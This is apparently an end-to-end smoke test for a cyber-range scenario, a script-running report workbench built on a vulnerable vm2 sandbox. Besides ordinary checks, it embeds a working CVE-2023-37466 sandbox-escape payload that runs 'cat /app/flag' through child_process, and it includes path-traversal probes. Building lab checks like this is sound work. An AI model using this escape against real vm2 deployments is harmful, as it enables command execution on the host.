#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CNS-A 靶场场景 11（supply-chain-node-express）端到端冒烟测试。

仅依赖 Python 3 标准库，覆盖：
  1. /healthz 健康检查
  2. 首页为浅色「衡云报表 · 报表脚本工作台」，不含题面、Hint、分值、Flag 表单或 /verify 入口
  3. 首页、健康检查、静态资源不直接泄露 Flag
  4. 样式表与前端脚本可正常加载，前端仅用 textContent 渲染输出
  5. 正常表达式、console.log、聚合脚本与返回值/输出展示
  6. 默认沙箱不暴露 process / require / module，普通脚本读不到环境变量中的 Flag
  7. 空脚本、非字符串、超长脚本、畸形 JSON、错误 HTTP 方法的输入校验
  8. 运行时错误与死循环超时的处理
  9. /verify 对错误、缺失、空值、非字符串、畸形 JSON、空请求体返回 passed=false
 10. 真实利用 CVE-2023-37466（vm2@3.9.19）逃逸沙箱，从 /app/flag 读取 Flag
 11. /verify 接受逃逸得到的 Flag
 12. Flag 文件与静态目录穿越路径无法经 HTTP 直接读取
 13. 逃逸后主功能与健康检查仍然可用
 14. 基础安全响应头（CSP / nosniff / 不暴露 X-Powered-By）

用法：
  python scripts/smoke_test.py --base-url http://127.0.0.1:3000 \
      --expected-flag "flag{dev_supply_chain_node_express_2026}"

退出码：0 全部通过；1 存在失败项。
"""

from __future__ import annotations

import argparse
import json
import re
import sys
import urllib.error
import urllib.request
from typing import Any

DEFAULT_BASE_URL = "http://127.0.0.1:3000"
FLAG_PATTERN = re.compile(r"flag\{[^{}\r\n]+\}")

# CVE-2023-37466 的公开 PoC（GHSA-cchq-frgv-rjh5，Promise[@@species] 绕过 handler 清洗）。
# vm2@3.9.19 在 Node.js 20.20.2 上实测可用；在 reject handler 中通过宿主异常
# err.constructor.constructor('return process')() 取得 process，再 require child_process 读取 /app/flag。
EXPLOIT_SCRIPT = """async function fn() {
  (function stack() {
    new Error().stack;
    stack();
  })();
}

p = fn();
p.constructor = {
  [Symbol.species]: class FakePromise {
    constructor(executor) {
      executor(
        (x) => x,
        (err) => {
          const childProcess = err.constructor.constructor('return process')().mainModule.require('child_process');
          const flag = childProcess.execSync('cat /app/flag').toString().trim();
          console.log(flag);
        }
      );
    }
  }
};
p.then();
"""

AGGREGATION_SCRIPT = """const orders = [
  { channel: '线上商城', amount: 12800 },
  { channel: '线下门店', amount: 9600 }
];
const total = orders.reduce((sum, order) => sum + order.amount, 0);
console.log('订单笔数：' + orders.length);
console.log('合计：￥' + total.toLocaleString('zh-CN'));
total;"""


def encode_json(payload: Any) -> bytes:
    return json.dumps(payload, ensure_ascii=False).encode("utf-8")


def call(
    opener: urllib.request.OpenerDirector,
    method: str,
    url: str,
    data: bytes | None = None,
    headers: dict[str, str] | None = None,
    timeout: float = 20.0,
) -> tuple[int, dict[str, str], str, str]:
    """返回 (status, headers, body_text, final_url)；4xx/5xx 与连接错误不抛异常。"""
    request = urllib.request.Request(url, data=data, method=method, headers=headers or {})
    try:
        with opener.open(request, timeout=timeout) as response:
            response_headers = {key.lower(): value for key, value in response.headers.items()}
            body = response.read().decode("utf-8", errors="replace")
            return response.status, response_headers, body, response.geturl()
    except urllib.error.HTTPError as error:
        response_headers = (
            {key.lower(): value for key, value in error.headers.items()} if error.headers else {}
        )
        body = error.read().decode("utf-8", errors="replace") if error.fp else ""
        return error.code, response_headers, body, error.geturl()
    except (urllib.error.URLError, TimeoutError, OSError) as error:
        return 0, {}, f"<request failed: {error}>", url


def json_post(
    opener: urllib.request.OpenerDirector,
    url: str,
    payload: Any,
    timeout: float = 30.0,
) -> tuple[int, dict[str, str], str, str]:
    return call(
        opener,
        "POST",
        url,
        data=encode_json(payload),
        headers={
            "Content-Type": "application/json; charset=utf-8",
            "Accept": "application/json",
        },
        timeout=timeout,
    )


def parse_json(body: str) -> dict[str, Any]:
    try:
        value = json.loads(body)
    except (json.JSONDecodeError, TypeError):
        return {}
    return value if isinstance(value, dict) else {}


class Checker:
    def __init__(self) -> None:
        self.passed = 0
        self.failed = 0

    def check(self, name: str, condition: bool, detail: str = "") -> None:
        if condition:
            self.passed += 1
            print(f"[PASS] {name}" + (f" | {detail}" if detail else ""))
        else:
            self.failed += 1
            print(f"[FAIL] {name}" + (f" | {detail}" if detail else ""))


def main() -> int:
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(encoding="utf-8", errors="replace")
        except Exception:
            pass

    parser = argparse.ArgumentParser(description="supply-chain-node-express end-to-end smoke test")
    parser.add_argument(
        "--base-url",
        default=DEFAULT_BASE_URL,
        help=f"靶场实例访问地址（默认 {DEFAULT_BASE_URL}）",
    )
    parser.add_argument(
        "--expected-flag",
        default="",
        help="期望的 flag（调度器注入值）；不填则仅按 flag{...} 格式与 /verify 结果验证",
    )
    args = parser.parse_args()

    base = args.base_url.rstrip("/")
    expected = args.expected_flag.strip()
    checker = Checker()
    # 显式禁用系统代理，避免本地靶场请求被代理设置劫持。
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))

    print(f"=== supply-chain-node-express smoke test | base={base} | expected={expected or '(auto)'} ===")

    # ------------------------------------------------------------------
    # 1. 健康检查与首页
    # ------------------------------------------------------------------
    status, _, health_body, _ = call(opener, "GET", f"{base}/healthz")
    health = parse_json(health_body)
    checker.check(
        "healthz returns 200 UP",
        status == 200 and health.get("status") == "UP" and health.get("app") == "UP",
        f"HTTP {status} {health_body.strip()}",
    )

    status, home_headers, home, _ = call(opener, "GET", f"{base}/")
    checker.check(
        "home page renders the light report script workbench UI",
        status == 200
        and all(
            token in home
            for token in (
                "衡云报表",
                "报表脚本工作台",
                'id="script"',
                'id="runBtn"',
                "/static/style.css",
                "/static/app.js",
                "标准输出",
                "返回值",
            )
        ),
        f"HTTP {status} bytes={len(home.encode('utf-8'))}",
    )

    forbidden_tokens = (
        "题面",
        "题目",
        "Hint",
        "hint",
        "分值",
        "提交 Flag",
        "flag{",
        "/verify",
        "CVE-",
        "vm2",
        "漏洞",
        "供应链",
        "沙箱逃逸",
        "旧版",
        "Flag",
        "靶场",
    )
    checker.check(
        "home page contains no challenge hints, verify endpoint or flag form",
        all(token not in home for token in forbidden_tokens)
        and 'name="flag"' not in home,
        "only brand, script editor, result panel and usage notes are rendered",
    )

    checker.check(
        "health and home do not directly leak the flag",
        "flag{" not in health_body
        and not FLAG_PATTERN.search(home)
        and (not expected or (expected not in health_body and expected not in home)),
        "no flag value in /healthz or /",
    )

    # ------------------------------------------------------------------
    # 2. 静态资源
    # ------------------------------------------------------------------
    status_css, css_headers, css, _ = call(opener, "GET", f"{base}/static/style.css")
    checker.check(
        "light-theme stylesheet is served with the expected content type and layout rules",
        status_css == 200
        and "text/css" in css_headers.get("content-type", "")
        and all(
            rule in css
            for rule in (".workspace", ".editor__input", ".block__body", ".status.is-ok", "@media")
        ),
        f"HTTP {status_css} Content-Type={css_headers.get('content-type', '')} bytes={len(css)}",
    )

    status_js, js_headers, app_js, _ = call(opener, "GET", f"{base}/static/app.js")
    checker.check(
        "front-end script calls /api/run and renders with textContent (no HTML sinks)",
        status_js == 200
        and "/api/run" in app_js
        and "textContent" in app_js
        and all(
            sink not in app_js
            for sink in ("innerHTML", "insertAdjacentHTML", "outerHTML", "document.write", "eval(")
        ),
        f"HTTP {status_js} Content-Type={js_headers.get('content-type', '')} bytes={len(app_js)}",
    )

    status_favicon, _, favicon, _ = call(opener, "GET", f"{base}/static/favicon.svg")
    checker.check(
        "static assets do not contain the flag",
        all(
            not FLAG_PATTERN.search(asset) and (not expected or expected not in asset)
            for asset in (css, app_js, favicon)
        ),
        f"style.css={status_css}, app.js={status_js}, favicon.svg={status_favicon}",
    )

    # ------------------------------------------------------------------
    # 3. 正常业务功能
    # ------------------------------------------------------------------
    status, _, body, _ = json_post(opener, f"{base}/api/run", {"script": "1 + 1"})
    result = parse_json(body)
    checker.check(
        "normal expression `1 + 1` returns result 2",
        status == 200
        and result.get("ok") is True
        and result.get("result") == "2"
        and result.get("output") == []
        and result.get("error") is None,
        f"HTTP {status} {body.strip()}",
    )

    status, _, body, _ = json_post(opener, f"{base}/api/run", {"script": "console.log(1 + 1)"})
    result = parse_json(body)
    checker.check(
        "normal console.log output is captured on stdout",
        status == 200
        and result.get("ok") is True
        and result.get("output") == ["2"]
        and result.get("result") is None,
        f"HTTP {status} output={result.get('output')}",
    )

    status, _, body, _ = json_post(opener, f"{base}/api/run", {"script": AGGREGATION_SCRIPT})
    result = parse_json(body)
    output_lines = result.get("output") if isinstance(result.get("output"), list) else []
    checker.check(
        "report aggregation script returns formatted stdout and the numeric result",
        status == 200
        and result.get("ok") is True
        and any("￥22,400" in str(line) for line in output_lines)
        and result.get("result") == "22400",
        f"HTTP {status} output={output_lines} result={result.get('result')}",
    )

    # ------------------------------------------------------------------
    # 4. 默认沙箱隔离（不通过逃逸不应读到 Flag）
    # ------------------------------------------------------------------
    isolation_script = "console.log(typeof process, typeof require, typeof module, typeof globalThis.process)"
    status, _, body, _ = json_post(opener, f"{base}/api/run", {"script": isolation_script})
    result = parse_json(body)
    checker.check(
        "default sandbox exposes no process, require or module globals",
        status == 200
        and result.get("ok") is True
        and result.get("output") == ["undefined undefined undefined undefined"],
        f"HTTP {status} output={result.get('output')}",
    )

    status, _, body, _ = json_post(
        opener,
        f"{base}/api/run",
        {"script": "console.log('leak=' + process.env.FLAG)"},
    )
    result = parse_json(body)
    checker.check(
        "ordinary script attempt to read process.env.FLAG fails without leaking the flag",
        status == 200
        and result.get("ok") is False
        and "process is not defined" in (result.get("error") or "")
        and (not expected or expected not in body)
        and not FLAG_PATTERN.search(body),
        f"HTTP {status} error={result.get('error')}",
    )

    # ------------------------------------------------------------------
    # 5. 运行时错误与超时
    # ------------------------------------------------------------------
    status, _, body, _ = json_post(opener, f"{base}/api/run", {"script": 'throw new Error("boom")'})
    result = parse_json(body)
    checker.check(
        "runtime error is reported in the error section without crashing the service",
        status == 200
        and result.get("ok") is False
        and "boom" in (result.get("error") or "")
        and result.get("timedOut") is False,
        f"HTTP {status} error={result.get('error')}",
    )

    status, _, body, _ = json_post(opener, f"{base}/api/run", {"script": "while (true) {}"}, timeout=30.0)
    result = parse_json(body)
    checker.check(
        "infinite loop is terminated by the 3s script timeout",
        status == 200
        and result.get("ok") is False
        and result.get("timedOut") is True
        and "timed out" in (result.get("error") or "").lower(),
        f"HTTP {status} timedOut={result.get('timedOut')} durationMs={result.get('durationMs')}",
    )

    # ------------------------------------------------------------------
    # 6. 输入校验
    # ------------------------------------------------------------------
    status, _, body, _ = json_post(opener, f"{base}/api/run", {"script": "   "})
    result = parse_json(body)
    checker.check(
        "empty script is rejected with 400",
        status == 400 and result.get("ok") is False and isinstance(result.get("error"), str) and bool(result.get("error")),
        f"HTTP {status} error={result.get('error')}",
    )

    status, _, body, _ = json_post(opener, f"{base}/api/run", {"script": 42})
    result = parse_json(body)
    checker.check(
        "non-string script is rejected with 400",
        status == 400 and result.get("ok") is False and bool(result.get("error")),
        f"HTTP {status} error={result.get('error')}",
    )

    status, _, body, _ = json_post(opener, f"{base}/api/run", {"script": "a" * 20001})
    result = parse_json(body)
    checker.check(
        "oversized script is rejected with 400",
        status == 400 and result.get("ok") is False and "过长" in str(result.get("error")),
        f"HTTP {status} error={result.get('error')}",
    )

    status, _, body, _ = call(
        opener,
        "POST",
        f"{base}/api/run",
        data=b"{not-json",
        headers={"Content-Type": "application/json", "Accept": "application/json"},
    )
    result = parse_json(body)
    checker.check(
        "malformed JSON to /api/run is rejected with a JSON 400",
        status == 400 and result.get("ok") is False and bool(result.get("error")),
        f"HTTP {status} {body.strip()}",
    )

    status, _, body, _ = call(opener, "GET", f"{base}/api/run")
    result = parse_json(body)
    checker.check(
        "GET /api/run is not exposed as a run endpoint",
        status == 404 and result.get("ok") is False,
        f"HTTP {status} {body.strip()}",
    )

    # ------------------------------------------------------------------
    # 7. /verify 负例
    # ------------------------------------------------------------------
    negative_cases = (
        ("/verify rejects wrong flag", {"flag": "flag{definitely_wrong}"}),
        ("/verify rejects missing flag field", {"not_flag": "x"}),
        ("/verify rejects empty flag", {"flag": ""}),
        ("/verify rejects non-string flag", {"flag": 12345}),
    )
    for name, payload in negative_cases:
        status, _, body, _ = json_post(opener, f"{base}/verify", payload)
        checker.check(
            name,
            status == 200
            and parse_json(body).get("passed") is False
            and (not expected or expected not in body),
            f"HTTP {status} {body.strip()}",
        )

    status, _, body, _ = call(
        opener,
        "POST",
        f"{base}/verify",
        data=b"{not-json",
        headers={"Content-Type": "application/json", "Accept": "application/json"},
    )
    checker.check(
        "/verify rejects malformed JSON with passed=false",
        status == 200 and parse_json(body).get("passed") is False,
        f"HTTP {status} {body.strip()}",
    )

    status, _, body, _ = call(
        opener,
        "POST",
        f"{base}/verify",
        data=b"",
        headers={"Accept": "application/json"},
    )
    checker.check(
        "/verify rejects an empty request body with passed=false",
        status == 200 and parse_json(body).get("passed") is False,
        f"HTTP {status} {body.strip()}",
    )

    # ------------------------------------------------------------------
    # 8. 真实漏洞利用：CVE-2023-37466 vm2 沙箱逃逸读取 /app/flag
    # ------------------------------------------------------------------
    status, _, body, _ = json_post(opener, f"{base}/api/run", {"script": EXPLOIT_SCRIPT}, timeout=30.0)
    exploit_result = parse_json(body)
    exploit_output = exploit_result.get("output") if isinstance(exploit_result.get("output"), list) else []
    exploit_text = "\n".join(str(line) for line in exploit_output)
    match = FLAG_PATTERN.search(exploit_text)
    extracted = match.group(0) if match else ""
    checker.check(
        "CVE-2023-37466 (vm2@3.9.19) sandbox escape returns the flag in script stdout",
        status == 200 and exploit_result.get("ok") is True and bool(extracted),
        f"HTTP {status} durationMs={exploit_result.get('durationMs')} extracted={extracted or '(none)'}",
    )

    if expected:
        checker.check(
            "flag extracted through the vm2 escape equals the expected injected flag",
            extracted == expected,
            f"expected={expected} extracted={extracted}",
        )
    else:
        checker.check(
            "flag extracted through the vm2 escape matches the flag format",
            bool(re.fullmatch(r"flag\{[^{}\r\n]+\}", extracted)),
            f"extracted={extracted}",
        )

    status, _, body, _ = json_post(opener, f"{base}/verify", {"flag": extracted})
    checker.check(
        "/verify accepts the flag obtained through the vm2 escape",
        status == 200 and parse_json(body).get("passed") is True and extracted != "",
        f"HTTP {status} {body.strip()} | extracted={extracted}",
    )

    # ------------------------------------------------------------------
    # 9. Flag 文件不能被 HTTP 直接访问
    # ------------------------------------------------------------------
    flag_paths = ("/flag", "/flag.txt", "/app/flag", "/app/flag.txt")
    traversal_paths = (
        "/static/../flag",
        "/static/%2e%2e/flag",
        "/static/..%2fflag.txt",
        "/static/%2e%2e%2fflag.txt",
    )
    path_checks_ok = True
    path_details: list[str] = []
    for path in flag_paths:
        path_status, _, path_body, _ = call(opener, "GET", f"{base}{path}")
        path_details.append(f"{path}={path_status}")
        if path_status != 404 or FLAG_PATTERN.search(path_body):
            path_checks_ok = False
    for path in traversal_paths:
        path_status, _, path_body, _ = call(opener, "GET", f"{base}{path}")
        path_details.append(f"{path}={path_status}")
        if path_status not in (400, 403, 404) or FLAG_PATTERN.search(path_body):
            path_checks_ok = False
    checker.check(
        "flag files and static path traversal cannot be read over HTTP",
        path_checks_ok,
        ", ".join(path_details),
    )

    # ------------------------------------------------------------------
    # 10. 逃逸后主功能与健康检查仍可用
    # ------------------------------------------------------------------
    status, _, body, _ = json_post(opener, f"{base}/api/run", {"script": "6 * 7"})
    checker.check(
        "normal script execution still works after the escape",
        status == 200 and parse_json(body).get("ok") is True and parse_json(body).get("result") == "42",
        f"HTTP {status} result={parse_json(body).get('result')}",
    )

    status, _, health_after_body, _ = call(opener, "GET", f"{base}/healthz")
    checker.check(
        "service remains healthy after the escape and the timeout attempt",
        status == 200 and parse_json(health_after_body).get("status") == "UP",
        f"HTTP {status} {health_after_body.strip()}",
    )

    # ------------------------------------------------------------------
    # 11. 基础安全响应头
    # ------------------------------------------------------------------
    csp = home_headers.get("content-security-policy", "")
    checker.check(
        "home response sets CSP/nosniff headers and hides X-Powered-By",
        "default-src 'self'" in csp
        and home_headers.get("x-content-type-options") == "nosniff"
        and "x-powered-by" not in home_headers,
        f"CSP={'present' if csp else 'missing'} nosniff={home_headers.get('x-content-type-options')}",
    )

    total = checker.passed + checker.failed
    print(f"=== RESULT: {checker.passed}/{total} checks passed, {checker.failed} failed ===")
    return 0 if checker.failed == 0 else 1


if __name__ == "__main__":
    sys.exit(main())
